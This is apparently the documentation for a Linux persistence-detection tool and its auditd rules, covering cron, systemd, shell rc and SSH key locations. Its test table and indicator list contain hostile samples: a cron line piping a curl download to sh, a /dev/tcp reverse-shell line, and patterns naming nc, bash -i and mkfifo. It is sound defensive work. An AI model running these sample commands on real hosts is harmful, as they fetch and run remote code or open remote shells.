# Detection: persistence via cron, systemd, shell rc and SSH keys

Two complementary layers:

- **auditd watch rules** (`configs/audit.rules`, deployed by `harden.sh --audit`): real-time record of who wrote to a persistence location. Portable form: `detections/sigma/persistence_auditd.yml`.
- **`persistwatch`** (`tools/persistwatch.cpp`): baseline and compare. It finds files that did not exist when the watch rules were loaded, and it inspects content.

| Rule | ATT&CK | Locations |
|---|---|---|
| PERSIST-CRON-01 | T1053.003 | `/etc/crontab`, `/etc/anacrontab`, `/etc/cron.{d,hourly,daily,weekly,monthly}`, `/var/spool/cron` |
| PERSIST-SYSTEMD-01 | T1543.002 | `/etc/systemd/{system,user}`, `/usr/local/lib/systemd/{system,user}`, `~/.config/systemd/user` |
| PERSIST-SHELLRC-01 | T1546.004 | `/etc/profile`, `/etc/profile.d`, `/etc/bash.bashrc`, `/etc/zsh`, `/etc/environment`, per-user `.bashrc` `.bash_profile` `.profile` `.zshrc` `.zshenv` `.zprofile` and similar |
| PERSIST-SSHKEY-01 | T1098.004 | `~/.ssh/authorized_keys`, `authorized_keys2`, `~/.ssh/rc`, `/etc/ssh/sshrc` |

Package-owned units under `/usr/lib/systemd/system` are intentionally excluded; they change on every upgrade and are covered by the package integrity detection planned for the supply chain step.

## Usage

```bash
sudo ./bin/persistwatch --baseline
sudo ./bin/persistwatch --check
sudo ./bin/persistwatch --scan
sudo ./configs/harden.sh --audit
sudo systemctl enable --now auditd
```

`--check` exits 2 on any difference. After reviewing a legitimate change, run `--baseline` again. The baseline stores only path, kind, SHA-256, mode and owner (file mode 0600); it never stores file contents and nothing leaves the machine.

## Alert format

```
[ALERT] PERSIST-CRON-01 T1053.003 HIGH change=added path=/etc/cron.d/evil sha256=<12 hex> detail=new-file;indicator:pipe-to-shell
```

- `change`: `added`, `modified`, `removed` (check) or `present` (scan)
- Severity: HIGH when an indicator or a world-writable mode is found, MEDIUM for any other addition or modification, LOW for removal
- Paths are escaped, so a file name containing a newline or tab cannot forge an alert line

## Content indicators (added or modified files only, first 64 KB)

`pipe-to-shell` (`curl` or `wget` piped to `sh`/`bash` on one line), `dev-tcp`, `dev-udp`, `nc-exec`, `bash-interactive`, `mkfifo`, `base64-decode`, `python-socket`, `shm-path` (`/dev/shm/`), `tmp-execstart` (`ExecStart=/tmp/` or `/var/tmp/`), plus `world-writable`. Use `--scan` on a host with no baseline to look for these in everything currently present.

## False positives

- `systemctl enable` and package installs create symlinks and units in `/etc/systemd/system`: expect MEDIUM changes after maintenance and re-baseline after review
- Users who legitimately reference `bash -i` or `base64 -d` in `.bashrc`
- `/etc/environment` and `/etc/profile.d` are edited by some desktop setup scripts

## Known limits

- An attacker with root can edit the baseline or stop auditd. Keep a copy of the baseline hash off the host
- auditd cannot watch a path that does not exist yet, so `harden.sh --audit` only emits rules for paths present when it runs. Files created later are caught by `persistwatch --check`, not in real time
- Not covered yet: `at`, XDG autostart, udev rules, PAM, `LD_PRELOAD` files, kernel modules, git hooks
- Indicators are string matches; encoded or obfuscated commands are not recognized

## Test cases

`make test-detect` builds a fake root in a temporary directory (nothing outside it is touched) and checks:

| Change after baseline | Expected |
|---|---|
| `/etc/cron.d/evil` with `curl http://example.com/x.sh \| sh` | PERSIST-CRON-01 HIGH added, `indicator:pipe-to-shell` |
| `/etc/cron.d/backup` set to mode 0666 | PERSIST-CRON-01 HIGH modified, `mode:0644>0666;world-writable` |
| File name containing a newline in `/etc/cron.d` | MEDIUM added, name escaped |
| `update.service` with `ExecStart=/dev/shm/.updater` | PERSIST-SYSTEMD-01 HIGH, `indicator:shm-path` |
| `backup.timer` benign | PERSIST-SYSTEMD-01 MEDIUM |
| `.bashrc` of a user with a `/dev/tcp/192.0.2.1/4444` line | PERSIST-SHELLRC-01 HIGH, `indicator:dev-tcp` |
| Alias appended to `/root/.bashrc` | PERSIST-SHELLRC-01 MEDIUM |
| Second key in `authorized_keys` | PERSIST-SSHKEY-01 MEDIUM |
| Removed `/etc/profile.d/locale.sh` | PERSIST-SHELLRC-01 LOW removed |
| Unchanged `/etc/profile`, `/etc/crontab`, `foo.service` | no alert |

The SHA-256 implementation is checked against `sha256sum`. The tests require Linux and are skipped elsewhere.

## Verifying the auditd layer on a lab VM

The auditd rules could not be loaded in the container used for development (no kernel audit support), so their syntax and behavior are unverified. `harden.sh --audit` generation, idempotency and rollback on a failed `augenrules --load` were tested with stub commands. Verify on a real Arch VM:

```bash
sudo pacman -S audit
sudo ./configs/harden.sh --audit
sudo systemctl enable --now auditd
sudo auditctl -l | grep secarch
echo '# lab test' | sudo tee -a /etc/cron.d/secarch-lab-test
sudo ausearch -k secarch_cron -i | tail
sudo rm /etc/cron.d/secarch-lab-test
```

Repeat with a harmless line appended to `~/.bashrc` (key `secarch_shellrc`) and a dummy unit in `/etc/systemd/system` (key `secarch_systemd`).
